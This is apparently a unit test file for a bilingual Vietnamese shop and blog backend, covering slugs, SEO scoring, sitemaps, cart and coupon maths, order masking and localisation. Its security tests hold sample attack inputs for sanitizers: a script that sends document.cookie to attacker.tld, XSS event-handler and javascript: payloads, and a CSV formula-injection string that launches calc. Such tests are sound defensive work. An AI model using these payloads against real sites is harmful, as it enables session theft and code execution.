import test from 'node:test';
import assert from 'node:assert/strict';
import {
  generateVietnameseSlug,
  extractTableOfContents,
  analyzePostSeo,
  buildSitemapXml,
  buildRssXml,
  validateAdminCredentials,
  DEFAULT_ADMIN_EMAIL,
  calculateCartTotals,
  calculateDiscountPercent,
  filterAndSortMagentoProducts,
  computeSalesAnalytics,
  sanitizeEditorialHtml,
  resolveAuthoritativeOrderItems,
  filterAndMaskPublicTrackedOrders,
  isValidOrderTrackingQuery,
  validateMediaUpload,
  matchEditorialShoppableProducts,
  buildOrdersAccountingCsv,
  sanitizeCsvCell,
} from './wpHelpers';
import {
  INITIAL_POSTS,
  INITIAL_SITE_OPTIONS,
  INITIAL_MAGENTO_PRODUCTS,
  INITIAL_MAGENTO_COUPONS,
  INITIAL_MAGENTO_ORDERS,
} from '../data/seedData';
import {
  resolveRequestLocale,
  localizeProduct,
  localizePost,
  formatBilingualCurrency,
  getApiMessage,
  ZPD_SCAFFOLDING_MODULES,
  ZPD_MASTERY_QUIZ,
} from '../i18n/bilingual';

test('generateVietnameseSlug converts Vietnamese diacritics into clean SEO slugs', () => {
  assert.equal(
    generateVietnameseSlug('Triết Lý Ánh Sáng & Đá Travertine 2026!'),
    'triet-ly-anh-sang-da-travertine-2026'
  );
  assert.equal(generateVietnameseSlug('Đẳng cấp đồng hồ cơ Thụy Sĩ'), 'dang-cap-dong-ho-co-thuy-si');
});

test('extractTableOfContents parses H2 and H3 tags and injects deterministic anchor IDs', () => {
  const sampleHtml = `<h2>Mục Lục Chính</h2><p>Đoạn văn</p><h3>Chi Tiết Kỹ Thuật</h3>`;
  const { headings, annotatedHtml } = extractTableOfContents(sampleHtml);
  assert.equal(headings.length, 2);
  assert.equal(headings[0].level, 2);
  assert.equal(headings[0].text, 'Mục Lục Chính');
  assert.equal(headings[0].id, 'muc-luc-chinh-1');
  assert.equal(headings[1].level, 3);
  assert.equal(annotatedHtml.includes('id="muc-luc-chinh-1"'), true);
});

test('analyzePostSeo evaluates Yoast-style SEO score accurately', () => {
  const post = INITIAL_POSTS[0];
  const result = analyzePostSeo({
    title: post.title,
    slug: post.slug,
    seoTitle: post.seo_title,
    seoDescription: post.seo_description,
    content: post.content,
  });
  assert.equal(result.score, 'good');
  assert.equal(result.wordCount > 80, true);
});

test('buildSitemapXml and buildRssXml generate valid XML structures', () => {
  const sitemap = buildSitemapXml('https://aurelia.vn', INITIAL_POSTS);
  assert.equal(sitemap.includes('<urlset'), true);
  assert.equal(sitemap.includes('/bai-viet/triet-ly-anh-sang-va-da-travertine-trong-khong-gian-lam-viec'), true);

  const rss = buildRssXml('https://aurelia.vn', INITIAL_SITE_OPTIONS, INITIAL_POSTS);
  assert.equal(rss.includes('<rss version="2.0">'), true);
  assert.equal(rss.includes('AURELIA CHRONICLE'), true);
});

test('validateAdminCredentials authenticates quocduy240@gmail.com with ADMIN_TOKEN password', () => {
  const envToken = 'test-server-admin-token-2026';
  assert.equal(DEFAULT_ADMIN_EMAIL, 'quocduy240@gmail.com');

  const ok = validateAdminCredentials({
    email: 'quocduy240@gmail.com',
    password: envToken,
    expectedToken: envToken,
  });
  assert.equal(ok.valid, true);
  assert.equal(ok.email, 'quocduy240@gmail.com');

  const wrongEmail = validateAdminCredentials({
    email: 'other@gmail.com',
    password: envToken,
    expectedToken: envToken,
  });
  assert.equal(wrongEmail.valid, false);

  const wrongPass = validateAdminCredentials({
    email: 'quocduy240@gmail.com',
    password: 'wrong-token',
    expectedToken: envToken,
  });
  assert.equal(wrongPass.valid, false);
});

test('Magento calculateCartTotals & calculateDiscountPercent compute discounts and coupon caps accurately', () => {
  assert.equal(calculateDiscountPercent(68500000, 76000000), 10);

  const items = [
    {
      sku: 'AUR-AUD-002',
      name: 'Loa Kiểm Âm Phòng Thu Acoustic Reference M1',
      price: 42900000,
      original_price: 48000000,
      qty: 1,
      image_url: '/img.jpg',
      category_name: 'Âm Thanh Hi-Res',
    },
  ];

  const withAurelia10 = calculateCartTotals(items, 'AURELIA10', INITIAL_MAGENTO_COUPONS);
  assert.equal(withAurelia10.subtotal_amount, 42900000);
  assert.equal(withAurelia10.discount_amount, 4290000);
  assert.equal(withAurelia10.total_amount, 38610000);
  assert.equal(withAurelia10.applied_coupon, 'AURELIA10');

  // Test invalid coupon
  const withInvalid = calculateCartTotals(items, 'INVALID99', INITIAL_MAGENTO_COUPONS);
  assert.equal(withInvalid.discount_amount, 0);
  assert.equal(Boolean(withInvalid.coupon_error), true);
});

test('Magento filterAndSortMagentoProducts and computeSalesAnalytics work accurately', () => {
  const horologyOnly = filterAndSortMagentoProducts(INITIAL_MAGENTO_PRODUCTS, {
    categoryId: 'horology',
    sort: 'price_asc',
  });
  assert.equal(horologyOnly.length, 3);
  assert.equal(horologyOnly[0].price <= horologyOnly[1].price, true);

  const skuSearch = filterAndSortMagentoProducts(INITIAL_MAGENTO_PRODUCTS, {
    search: 'AUR-COF-003',
  });
  assert.equal(skuSearch.length, 1);
  assert.equal(skuSearch[0].sku, 'AUR-COF-003');

  const analytics = computeSalesAnalytics(INITIAL_MAGENTO_ORDERS, INITIAL_MAGENTO_PRODUCTS);
  assert.equal(analytics.totalOrders, 4);
  assert.equal(analytics.completedRevenue, 75300000);
  assert.equal(analytics.totalGmv > 150000000, true);
  assert.equal(analytics.lowStockCount >= 3, true);
});

test('Security: sanitizeEditorialHtml neutralizes XSS scripts, event handlers, and javascript: URIs', () => {
  const maliciousHtml = `
    <h2>Bài viết Kiến trúc</h2>
    <script>fetch('https://attacker.tld/steal?c=' + document.cookie)</script>
    <img src="x" onerror="alert('XSS')" alt="Travertine" />
    <a href="javascript:alert(1)" onclick="evil()">Liên kết</a>
    <iframe src="https://evil.example.com"></iframe>
    <svg onload="alert(2)"></svg>
  `;
  const cleaned = sanitizeEditorialHtml(maliciousHtml);
  assert.equal(cleaned.includes('<script'), false);
  assert.equal(cleaned.includes('onerror='), false);
  assert.equal(cleaned.includes('onclick='), false);
  assert.equal(cleaned.includes('javascript:'), false);
  assert.equal(cleaned.includes('<iframe'), false);
  assert.equal(cleaned.includes('<svg'), false);
  assert.equal(cleaned.includes('<h2>Bài viết Kiến trúc</h2>'), true);
});

test('Security: resolveAuthoritativeOrderItems prevents client-side price tampering and negative quantity attacks', () => {
  // Attempt to buy a 68,500,000 VND Chronograph watch (AUR-HOR-001) for 1 VND by tampering with client payload
  const tamperedPayload = [
    {
      sku: 'AUR-HOR-001',
      name: 'Tampered Watch',
      price: 1,
      qty: 2,
    },
  ];

  const resolved = resolveAuthoritativeOrderItems(tamperedPayload, INITIAL_MAGENTO_PRODUCTS);
  assert.equal(resolved.valid, true);
  assert.equal(resolved.items.length, 1);
  assert.equal(resolved.items[0].price, 68500000);
  assert.equal(resolved.items[0].qty, 2);

  // Attempt negative quantity or excess stock quantity
  const negativeQty = resolveAuthoritativeOrderItems(
    [{ sku: 'AUR-HOR-001', qty: -3 }],
    INITIAL_MAGENTO_PRODUCTS
  );
  assert.equal(negativeQty.valid, false);

  const excessStock = resolveAuthoritativeOrderItems(
    [{ sku: 'AUR-HOR-001', qty: 999 }],
    INITIAL_MAGENTO_PRODUCTS
  );
  assert.equal(excessStock.valid, false);
});

test('Security: filterAndMaskPublicTrackedOrders blocks BOLA substring enumeration and masks PII', () => {
  // Single-character or partial prefix query must be rejected
  assert.equal(isValidOrderTrackingQuery('0'), false);
  assert.equal(isValidOrderTrackingQuery('AUR-2026'), false);
  assert.deepEqual(filterAndMaskPublicTrackedOrders(INITIAL_MAGENTO_ORDERS, '09'), []);

  // Exact order code succeeds and masks phone/email PII
  const exactResults = filterAndMaskPublicTrackedOrders(INITIAL_MAGENTO_ORDERS, 'AUR-2026-8801');
  assert.equal(exactResults.length, 1);
  assert.equal(exactResults[0].order_code, 'AUR-2026-8801');
  assert.equal(exactResults[0].customer_phone.includes('****'), true);
  assert.equal(exactResults[0].customer_email.includes('***@'), true);
});

test('Security: validateMediaUpload blocks SVG/HTML XSS uploads and oversized files', () => {
  const safeJpg = validateMediaUpload({
    fileName: 'Stone Lamp 2026.JPG',
    mimeType: 'image/jpeg',
    byteLength: 245000,
  });
  assert.equal(safeJpg.valid, true);
  assert.equal(safeJpg.safeExt, 'jpg');

  const maliciousSvg = validateMediaUpload({
    fileName: 'exploit.svg',
    mimeType: 'image/svg+xml',
    byteLength: 1200,
  });
  assert.equal(maliciousSvg.valid, false);

  const oversizedFile = validateMediaUpload({
    fileName: 'banner.png',
    mimeType: 'image/png',
    byteLength: 10 * 1024 * 1024,
  });
  assert.equal(oversizedFile.valid, false);
});

test('Upgrade: matchEditorialShoppableProducts links editorial articles with relevant Magento SKUs', () => {
  const horologyPost = INITIAL_POSTS[1]; // Bài viết về đồng hồ cơ
  const matched = matchEditorialShoppableProducts(horologyPost, INITIAL_MAGENTO_PRODUCTS, 2);
  assert.equal(matched.length, 2);
  assert.equal(matched[0].category_id, 'horology');
});

test('Upgrade: buildOrdersAccountingCsv exports accounting ledger and blocks CSV formula injection', () => {
  assert.equal(sanitizeCsvCell('=cmd|"/c calc"!A0'), `"'=cmd|""/c calc""!A0"`);
  const csv = buildOrdersAccountingCsv(INITIAL_MAGENTO_ORDERS);
  assert.equal(csv.includes('"Mã Đơn Hàng"'), true);
  assert.equal(csv.includes('"AUR-2026-8801"'), true);
});

test('Bilingual & ZPD Pedagogy: resolveRequestLocale, localizeProduct/Post, and 4-Stage ZPD Scaffolding work accurately', () => {
  assert.equal(resolveRequestLocale('en', null), 'en');
  assert.equal(resolveRequestLocale(null, 'en-US,en;q=0.9'), 'en');
  assert.equal(resolveRequestLocale(null, 'vi-VN'), 'vi');

  const enWatch = localizeProduct(INITIAL_MAGENTO_PRODUCTS[0], 'en');
  assert.equal(enWatch.name.includes('Calibre 89'), true);
  assert.equal(enWatch.category_name, 'Horology & Craft');

  const enPost = localizePost(INITIAL_POSTS[0], 'en');
  assert.equal(enPost.title.includes('Travertine'), true);

  const dualCurrency = formatBilingualCurrency(68500000, 'en');
  assert.equal(dualCurrency.includes('$'), true);

  assert.equal(
    getApiMessage('unauthorized_admin', 'en').includes('Unauthorized'),
    true
  );

  // Verify 4 ZPD Stages and Quiz structure
  assert.equal(ZPD_SCAFFOLDING_MODULES.length, 4);
  assert.equal(ZPD_SCAFFOLDING_MODULES[0].steps.length >= 2, true);
  assert.equal(ZPD_MASTERY_QUIZ.length, 3);
});


